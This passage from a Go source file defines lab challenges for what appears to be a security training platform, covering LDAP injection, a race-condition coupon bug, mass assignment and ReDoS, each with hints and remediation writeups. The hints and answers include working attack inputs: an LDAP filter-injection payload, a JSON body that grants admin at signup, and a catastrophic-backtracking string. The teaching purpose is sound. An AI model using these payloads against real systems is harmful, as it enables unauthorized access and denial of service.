			`Try: admin)(|(uid=*  — the resulting filter becomes (&(uid=admin)(|(uid=*)(userPassword=...))) which matches any user named admin regardless of password.`,
		},
		Writeup: `**Why it works**: LDAP filters concatenated from user input let an attacker reshape the boolean expression. Closing the ` + "`(uid=...)`" + ` early and OR'ing with a wildcard makes the filter match without needing the right password.

**Fix**:
1. **Escape LDAP special characters** in user input: ` + "`( ) * \\ NUL`" + `. Most LDAP libraries have a built-in escape function.
2. Better: don't authenticate by LDAP-filter substring at all. Look up the user's DN by username, then call ` + "`bind`" + ` with the supplied password — LDAP's bind operation is the authoritative check.`,
	},

	{
		ID:         "race-condition-coupon",
		Title:      "Race Condition: redeem coupon twice",
		Category:   "Concurrency",
		Difficulty: "advanced",
		Points:     150,
		Tags:       []string{"owasp-a04", "race-condition", "toctou"},
		Briefing: `A "first-time signup bonus" endpoint:

    if not user.bonus_redeemed:
        credit_account(user, 100)
        user.bonus_redeemed = True
        user.save()

Your job: describe (in one short phrase) the attack that lets the user redeem the bonus **multiple times** despite the check.`,
		Scenario: `The "check then act" sequence has a gap. Two concurrent requests can both pass the ` + "`if`" + ` before either writes ` + "`bonus_redeemed = True`" + `.

Submit the **name** of this class of bug (lowercase, no spaces — e.g. ` + "`some-bug-name`" + `). Aliases also accepted.`,
		InputLabel: "Bug class name.",
		InputHint:  "Two well-known names. Both start with words that begin with 'race' or 'time-of-check'.",
		Hints: []string{
			"It's a 'race condition' — specifically the 'time-of-check to time-of-use' (TOCTOU) flavour.",
		},
		Writeup: `**Why it works**: between reading ` + "`bonus_redeemed`" + ` and writing it, the database state is the same for any concurrent request. Both pass the check, both credit, both write — net effect: bonus redeemed twice.

**Fix**:
1. **Atomic update** — let the database enforce the check in a single statement:
` + "```sql\n" + `UPDATE users SET balance = balance + 100, bonus_redeemed = TRUE
WHERE id = ? AND bonus_redeemed = FALSE
RETURNING bonus_redeemed
` + "```\n" + `If two requests race, exactly one ` + "`UPDATE`" + ` returns a row.
2. **Row-level locks** (` + "`SELECT ... FOR UPDATE`" + ` inside a transaction) work too but are slower.
3. **Idempotency tokens** — generate a unique key on the client, store applied keys; if the same key arrives twice, ignore the second.`,
	},

	{
		ID:         "mass-assignment",
		Title:      "Mass Assignment: become admin via signup",
		Category:   "Access Control",
		Difficulty: "intermediate",
		Points:     90,
		Tags:       []string{"owasp-a01", "mass-assignment"},
		Briefing: `A naive signup endpoint:

    POST /signup { ...whatever JSON the client sends... }
    user = User(**request.json)
    db.save(user)

The User model has an ` + "`is_admin`" + ` boolean. The signup form only shows email + password, but the JSON body isn't whitelisted server-side.

Your job: write the JSON body that signs you up as an **admin**.`,
		Scenario: `Submit the full JSON body.`,
		InputLabel: "Your JSON body.",
		InputHint:  "Just include the extra field alongside the legitimate ones.",
		Hints: []string{
			`{"email":"alice@example.com","password":"hunter2","is_admin":true}`,
		},
		Writeup: `**Why it works**: ` + "`User(**request.json)`" + ` blindly maps every key in the request to a column. Any field the model defines becomes settable — including privilege flags the UI never exposes.

**Fix**:
1. **Whitelist explicitly.** Define a "create-user" DTO with only the fields a signup is allowed to set:
` + "```python\n" + `class SignupSchema(BaseModel):
    email: EmailStr
    password: str
    # No is_admin, no created_at, no balance...
` + "```\n" + `
2. Use a serialiser/validator (Pydantic, Joi, Zod, Mongoose) that drops unknown fields by default.
3. Defence in depth: privilege changes should require a separate admin-only endpoint, not be a column on the user model that anyone with write access can flip.`,
	},

	{
		ID:         "redos",
		Title:      "Regular Expression DoS (ReDoS)",
		Category:   "DoS",
		Difficulty: "advanced",
		Points:     130,
		Tags:       []string{"owasp-a04", "redos", "dos"},
		Briefing: `An email-validation regex is famously bad at backtracking:

    ^([a-zA-Z0-9])(([\\-.]|[_]+)?([a-zA-Z0-9]+))*(@)([a-zA-Z0-9]+)(([\\.\\-]?[a-zA-Z0-9]+)*)\\.([a-zA-Z]{2,})$

Your job: submit an input that takes **much longer than reasonable** (think seconds, not milliseconds) for this regex to evaluate — without ever matching.`,
		Scenario: `Catastrophic backtracking happens when the regex has overlapping ambiguous groups (here: ` + "`([a-zA-Z0-9])+`" + ` repeated alternatives) and the input is a long string of matching characters followed by **one character that prevents the final match** (so the engine retries every combination).

Submit the killer input.`,
		InputLabel: "Your input string.",
		InputHint:  "A long string of 'a's followed by a character the regex can't consume.",
		Hints: []string{
			"Something like 'aaaaaaaaaaaaaaaaaaaa!' — 20+ a's followed by '!'. Each added 'a' doubles the work the engine does before giving up.",
		},
		Writeup: `**Why it works**: backtracking regex engines (Perl, JavaScript, Python's ` + "`re`" + `, Java's ` + "`Pattern`" + `, .NET) try every combination of how an ambiguous quantifier can match. Patterns with nested quantifiers over overlapping character classes degrade to exponential time on adversarial inputs.

A 30-character ` + "`'a'×30 + '!'`" + ` input can take billions of steps in the engine of an email-validation regex.

**Fix**:
1. **Use a non-backtracking engine** like RE2 (Go's stdlib, ` + "`google-re2`" + ` library in Python). It runs in linear time but doesn't support backreferences.
2. **Audit** regexes with tools like ` + "`safe-regex`" + ` or ` + "`recheck`" + ` in CI.
3. **Set a timeout** on regex evaluation in code paths that take user input.
4. Validate emails by a simple rule (` + "`x@y.z`" + `) and confirm with a verification mail. Don't try to write a "real" RFC-5322 regex; nobody has gotten one right.`,
	},
}

// CatalogByID returns the lab metadata or nil.
func CatalogByID(id string) *Lab {
	for i := range Catalog {
		if Catalog[i].ID == id {
			return &Catalog[i]
		}
	}
	return nil
}
